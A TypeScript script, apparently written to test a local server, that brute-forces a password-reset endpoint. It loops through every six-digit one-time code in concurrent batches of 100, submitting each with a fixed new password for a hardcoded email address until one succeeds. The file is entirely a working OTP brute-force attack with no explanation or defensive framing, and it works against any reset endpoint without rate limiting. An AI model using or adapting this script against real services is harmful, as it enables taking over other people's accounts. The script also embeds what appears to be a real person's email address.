import axios from "axios";

let flag = false;

const sendRequest = async (otp: string) => {
  let data = JSON.stringify({
    email: "parteeksandhu2003@gmail.com",
    otp: otp,
    newPassword: "1234567890",
  });

  let config = {
    method: "post",
    maxBodyLength: Infinity,
    url: "http://localhost:3000/reset-password",
    headers: {
      "Content-Type": "application/json",
    },
    data: data,
  };

  await axios
    .request(config)
    .then((response) => {
      flag = true;
      console.log(JSON.stringify(response.data));
    })
    .catch((error) => {
      // console.log(error);
    });
};

async function main() {
  for (let i = 100000; i <= 999999; i += 100) {
    console.log(i);
    const p = [];
    for (let j = 0; j < 100; j++) {
      if (!flag) {
        p.push(sendRequest((i + j).toString()));
      } else break;
    }
    if (flag) break;
    await Promise.all(p);
  }
}

main();
